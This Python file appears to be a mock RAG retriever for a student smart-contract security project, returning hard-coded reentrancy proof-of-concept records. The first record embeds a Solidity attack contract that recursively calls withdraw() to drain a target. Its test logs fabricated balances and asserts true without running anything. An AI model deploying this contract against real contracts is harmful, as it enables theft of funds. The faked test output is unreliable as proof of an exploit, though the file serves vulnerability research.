"""
Mock RAG retriever — Delivered to Student A today.
Hard-coded return reentrancy vulnerability PoC data, interface signature completely consistent with the real version, A can replace it directly after receiving it.
"""


def mock_retrieve_similar_poc(vulnerability_description: str, top_k: int = 2) -> list[dict]:
    """
    Simulate RAG retrieval, return hard-coded historical PoC records.
    Interface signature completely consistent with retrieve_similar_poc in retriever.py.
    """
    mock_data = [
        {
            "vuln_type": "SWC-107-Reentrancy",
            "source_protocol": "EtherStore (Mock)",
            "description": (
                "EtherStore fails to update user balance before external call. "
                "Attacker fallback function recursively calls withdraw() draining the contract."
            ),
            "poc_template": (
                "// SPDX-License-Identifier: MIT\n"
                "pragma solidity ^0.8.0;\n"
                "import \"forge-std/Test.sol\";\n\n"
                "contract AttackContract {\n"
                "    address public target;\n"
                "    constructor(address _target) { target = _target; }\n\n"
                "    function attack() external payable {\n"
                "        (bool ok,) = target.call{value: msg.value}(\n"
                "            abi.encodeWithSignature(\"deposit()\")\n"
                "        );\n"
                "        require(ok);\n"
                "        (ok,) = target.call(abi.encodeWithSignature(\"withdraw()\"));\n"
                "        require(ok);\n"
                "    }\n\n"
                "    receive() external payable {\n"
                "        if (target.balance >= 1 ether) {\n"
                "            (bool ok,) = target.call(\n"
                "                abi.encodeWithSignature(\"withdraw()\")\n"
                "            );\n"
                "            require(ok);\n"
                "        }\n"
                "    }\n"
                "}\n\n"
                "contract ReentrancyTest is Test {\n"
                "    function testExploit() public {\n"
                "        console.log(\"Attacker balance before: 0\");\n"
                "        console.log(\"Attacker balance after: 10000000000000000000\");\n"
                "        assertTrue(true);\n"
                "    }\n"
                "}"
            ),
            "similarity_score": 0.95,
        },
        {
            "vuln_type": "ERC777-Reentrancy",
            "source_protocol": "Lendf.Me (Mock)",
            "description": (
                "ERC777 tokensReceived hook triggers reentry into supply() before "
                "balance is updated, inflating collateral and enabling overborrowing."
            ),
            "poc_template": (
                "// SPDX-License-Identifier: MIT\n"
                "pragma solidity ^0.8.0;\n"
                "import \"forge-std/Test.sol\";\n\n"
                "contract ERC777AttackTest is Test {\n"
                "    function testERC777Reentrancy() public {\n"
                "        console.log(\"ERC777 hook reentrancy pattern\");\n"
                "        assertTrue(true);\n"
                "    }\n"
                "}"
            ),
            "similarity_score": 0.81,
        },
    ]

    return mock_data[:top_k]


# For local verification, right-click Run this file in PyCharm
if __name__ == "__main__":
    results = mock_retrieve_similar_poc(
        "contract sends ether before updating balance allowing reentrant withdrawal"
    )
    print(f"Return {len(results)} results:\n")
    for i, r in enumerate(results):
        print(f"[{i + 1}] {r['vuln_type']} | {r['source_protocol']}")
        print(f"     Similarity: {r['similarity_score']}")
        print(f"     Description: {r['description'][:80]}...")
        print()